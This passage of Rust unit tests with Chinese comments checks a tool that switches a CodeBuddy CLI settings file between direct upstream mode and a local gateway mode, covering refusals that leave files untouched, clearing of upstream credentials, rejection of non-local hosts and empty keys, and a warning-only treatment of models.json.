    /// ★★ 写入口的守卫：网关模式下必须**拒绝**，且文案要同时说清「为什么」与「怎么办」。
    ///
    /// 变异验证：把 `ensure_not_gateway_mode` 的三处调用删掉 ⇒ 本用例仍绿（它只测守卫本身），
    /// 所以真正钉住接线的是「三个入口各自的返回」—— 见下一条。
    #[test]
    fn guard_rejects_writes_in_gateway_mode() {
        let dir = helper_test_dir();
        let codebuddy = dir.join(SETTINGS_DIR);
        fs::create_dir_all(&codebuddy).unwrap();
        let _guard = crate::modules::config::HomeOverrideGuard::set(&dir);

        // 直连模式：放行。
        fs::write(
            codebuddy.join(SETTINGS_FILE),
            json!({ "env": {} }).to_string(),
        )
        .unwrap();
        assert!(ensure_not_gateway_mode("测试").is_ok());

        // 网关模式：拒绝，且文案要给出两条出路。
        fs::write(
            codebuddy.join(SETTINGS_FILE),
            json!({ "env": { "CODEBUDDY_BASE_URL": "http://127.0.0.1:57891" } }).to_string(),
        )
        .unwrap();
        let error = ensure_not_gateway_mode("切换 CLI 默认账号").expect_err("必须拒绝");
        assert!(
            error.contains("127.0.0.1:57891"),
            "要点名命中的地址：{error}"
        );
        assert!(error.contains("401"), "要说清混用的后果：{error}");
        assert!(error.contains("二选一"), "要给出两条出路：{error}");

        fs::remove_dir_all(&dir).unwrap();
    }

    /// 三个入口的**接线**：网关模式下 `set_active_account` 必须报错，
    /// 且**不改动** settings.json（这是「拒绝」而不是「改一半再报错」）。
    #[test]
    fn set_active_account_refuses_and_leaves_settings_untouched() {
        let dir = helper_test_dir();
        let codebuddy = dir.join(SETTINGS_DIR);
        fs::create_dir_all(&codebuddy).unwrap();
        let _guard = crate::modules::config::HomeOverrideGuard::set(&dir);

        let original = json!({
            "env": {
                "CODEBUDDY_BASE_URL": "http://127.0.0.1:57891",
                "CODEBUDDY_API_KEY": "sk-gateway-key",
            }
        })
        .to_string();
        fs::write(codebuddy.join(SETTINGS_FILE), &original).unwrap();

        let error = set_active_account("any-account").expect_err("网关模式下必须拒绝切号");
        assert!(error.contains("本机网关"), "{error}");
        assert_eq!(
            fs::read_to_string(codebuddy.join(SETTINGS_FILE)).unwrap(),
            original,
            "拒绝时必须一个字节都不改（网关 Key 不能被覆盖成上游 token）"
        );

        fs::remove_dir_all(&dir).unwrap();
    }

    // -----------------------------------------------------------------------
    // issue #109 §PR-2：一键切到本机网关模式
    // -----------------------------------------------------------------------

    /// 切网关模式要**写三个键、清两份上游凭据、保留其它 env**，且回读能验证生效。
    ///
    /// 变异验证：把 `object.remove(API_KEY_HELPER)` 或 `env.remove(CODEBUDDY_AUTH_TOKEN)`
    /// 删掉 ⇒ 对应断言红（那正是「两条通道混用」的成因）。
    #[test]
    fn enabling_gateway_mode_replaces_upstream_credentials() {
        let dir = helper_test_dir();
        let codebuddy = dir.join(SETTINGS_DIR);
        fs::create_dir_all(&codebuddy).unwrap();
        let _guard = crate::modules::config::HomeOverrideGuard::set(&dir);

        // 起点：直连模式（有上游 token、有 apiKeyHelper、还有一条与本次无关的 env）。
        fs::write(
            codebuddy.join(SETTINGS_FILE),
            json!({
                "apiKeyHelper": "/Users/me/.codebuddy-rotate/helper.cjs",
                "env": {
                    "CODEBUDDY_AUTH_TOKEN": "upstream-token",
                    "HTTPS_PROXY": "http://127.0.0.1:7890",
                    "CODEBUDDY_MODEL": "stale-model",
                }
            })
            .to_string(),
        )
        .unwrap();

        let out = enable_gateway_mode("http://127.0.0.1:57891/", "sk-gw-123", Some("glm-5.3"))
            .expect("应能切到网关模式");
        assert_eq!(out["ok"], json!(true));
        assert_eq!(
            out["baseUrl"],
            json!("http://127.0.0.1:57891"),
            "尾斜杠要去掉"
        );
        assert_eq!(out["model"], json!("glm-5.3"));
        assert_eq!(
            out["gatewayMode"],
            json!("http://127.0.0.1:57891"),
            "返回里要带上回读结果，调用方不必再猜"
        );

        let written: Value =
            serde_json::from_str(&fs::read_to_string(codebuddy.join(SETTINGS_FILE)).unwrap())
                .unwrap();
        let env = written["env"].as_object().expect("env 仍是对象");
        assert_eq!(env["CODEBUDDY_BASE_URL"], json!("http://127.0.0.1:57891"));
        assert_eq!(env["CODEBUDDY_API_KEY"], json!("sk-gw-123"));
        assert_eq!(env["CODEBUDDY_MODEL"], json!("glm-5.3"));
        assert!(
            !env.contains_key("CODEBUDDY_AUTH_TOKEN"),
            "上游 token 必须被清掉（否则两条通道混用）"
        );
        assert!(
            written.get("apiKeyHelper").is_none(),
            "apiKeyHelper 必须被清掉（macOS/Linux 的直连通道）"
        );
        assert_eq!(
            env["HTTPS_PROXY"],
            json!("http://127.0.0.1:7890"),
            "与本次无关的 env 必须保留"
        );

        fs::remove_dir_all(&dir).unwrap();
    }

    /// 不传 model ⇒ 删掉旧值（不能留下「上一把模型」）。
    #[test]
    fn enabling_gateway_mode_without_model_clears_the_stale_one() {
        let dir = helper_test_dir();
        let codebuddy = dir.join(SETTINGS_DIR);
        fs::create_dir_all(&codebuddy).unwrap();
        let _guard = crate::modules::config::HomeOverrideGuard::set(&dir);

        fs::write(
            codebuddy.join(SETTINGS_FILE),
            json!({ "env": { "CODEBUDDY_MODEL": "old-model" } }).to_string(),
        )
        .unwrap();
        enable_gateway_mode("http://127.0.0.1:57892", "sk-gw-456", None).expect("应成功");

        let written: Value =
            serde_json::from_str(&fs::read_to_string(codebuddy.join(SETTINGS_FILE)).unwrap())
                .unwrap();
        assert!(
            written["env"].get("CODEBUDDY_MODEL").is_none(),
            "不传 model 时必须删掉旧值: {written}"
        );

        fs::remove_dir_all(&dir).unwrap();
    }

    /// 入参守卫：非本机网关地址 / 空 Key 都必须拒绝（不能把 CLI 指到任意地址）。
    #[test]
    fn enabling_gateway_mode_rejects_foreign_hosts_and_empty_keys() {
        let dir = helper_test_dir();
        let codebuddy = dir.join(SETTINGS_DIR);
        fs::create_dir_all(&codebuddy).unwrap();
        let _guard = crate::modules::config::HomeOverrideGuard::set(&dir);
        fs::write(codebuddy.join(SETTINGS_FILE), json!({}).to_string()).unwrap();

        for bad in [
            "https://api.example.com",
            "http://127.0.0.1:8080",
            "http://192.168.1.5:57891",
        ] {
            let error = enable_gateway_mode(bad, "sk-x", None).expect_err("必须拒绝");
            assert!(error.contains("不是本机网关"), "{bad}: {error}");
        }
        let error = enable_gateway_mode("http://127.0.0.1:57891", "   ", None)
            .expect_err("空 Key 必须拒绝");
        assert!(error.contains("Key"), "{error}");

        // 拒绝时一个字节都不该改。
        let after = fs::read_to_string(codebuddy.join(SETTINGS_FILE)).unwrap();
        assert_eq!(after, json!({}).to_string(), "拒绝时不得改动 settings");

        fs::remove_dir_all(&dir).unwrap();
    }

    // -----------------------------------------------------------------------
    // issue #109 §PR-2 的另一半：切回直连
    // -----------------------------------------------------------------------

    /// 切回直连只删三个网关键，**其它 env 与上游凭据都不动**（后者由 install_helper 负责）。
    #[test]
    fn disabling_gateway_mode_removes_only_the_three_keys() {
        let dir = helper_test_dir();
        let codebuddy = dir.join(SETTINGS_DIR);
        fs::create_dir_all(&codebuddy).unwrap();
        let _guard = crate::modules::config::HomeOverrideGuard::set(&dir);

        fs::write(
            codebuddy.join(SETTINGS_FILE),
            json!({
                "env": {
                    "CODEBUDDY_BASE_URL": "http://127.0.0.1:57891",
                    "CODEBUDDY_API_KEY": "sk-gw-123",
                    "CODEBUDDY_MODEL": "glm-5.3",
                    "HTTPS_PROXY": "http://127.0.0.1:7890",
                }
            })
            .to_string(),
        )
        .unwrap();

        let out = disable_gateway_mode().expect("应能切回直连");
        assert_eq!(out["ok"], json!(true));
        assert_eq!(out["changed"], json!(true));
        assert_eq!(out["removed"], json!(3));
        assert_eq!(out["gatewayMode"], Value::Null, "切干净后不该再命中网关");
        assert_eq!(out["warning"], Value::Null);

        let written: Value =
            serde_json::from_str(&fs::read_to_string(codebuddy.join(SETTINGS_FILE)).unwrap())
                .unwrap();
        let env = written["env"].as_object().expect("env 仍在");
        for key in ["CODEBUDDY_BASE_URL", "CODEBUDDY_API_KEY", "CODEBUDDY_MODEL"] {
            assert!(!env.contains_key(key), "{key} 应被删掉");
        }
        assert_eq!(
            env["HTTPS_PROXY"],
            json!("http://127.0.0.1:7890"),
            "与本次无关的 env 必须保留"
        );
        assert_eq!(local_gateway_endpoint(), None);

        // 幂等：再调一次不报错、changed=false。
        let again = disable_gateway_mode().expect("幂等");
        assert_eq!(again["changed"], json!(false));

        fs::remove_dir_all(&dir).unwrap();
    }

    /// ★ `models.json` 里的网关地址**不自动删**（本工具没写过那个文件），只回 `warning`。
    ///
    /// 变异验证：把 `warning` 改成直接删 `models.json` ⇒ 本用例红（那是越权改用户文件）。
    #[test]
    fn disabling_gateway_mode_warns_but_does_not_touch_models_json() {
        let dir = helper_test_dir();
        let codebuddy = dir.join(SETTINGS_DIR);
        fs::create_dir_all(&codebuddy).unwrap();
        let _guard = crate::modules::config::HomeOverrideGuard::set(&dir);

        fs::write(
            codebuddy.join(SETTINGS_FILE),
            json!({ "env": { "CODEBUDDY_BASE_URL": "http://127.0.0.1:57891", "CODEBUDDY_API_KEY": "k" } })
                .to_string(),
        )
        .unwrap();
        let models =
            json!({ "models": [{ "id": "x", "url": "http://localhost:57892" }] }).to_string();
        fs::write(codebuddy.join(MODELS_FILE), &models).unwrap();

        let out = disable_gateway_mode().expect("settings 侧清理成功即可返回 ok");
        assert_eq!(out["changed"], json!(true));
        assert_eq!(
            out["gatewayMode"],
            json!("http://localhost:57892"),
            "仍命中说明来自 models.json"
        );
        let warning = out["warning"].as_str().expect("必须给出 warning");
        assert!(warning.contains("models.json"), "{warning}");
        assert!(
            warning.contains("没有写过"),
            "要说清「本工具没写过它」，否则用户会以为是我们留下的：{warning}"
        );
        assert_eq!(
            fs::read_to_string(codebuddy.join(MODELS_FILE)).unwrap(),
            models,
            "models.json 必须逐字节未变（越权改用户文件比留警告更危险）"
        );

        fs::remove_dir_all(&dir).unwrap();
    }
}
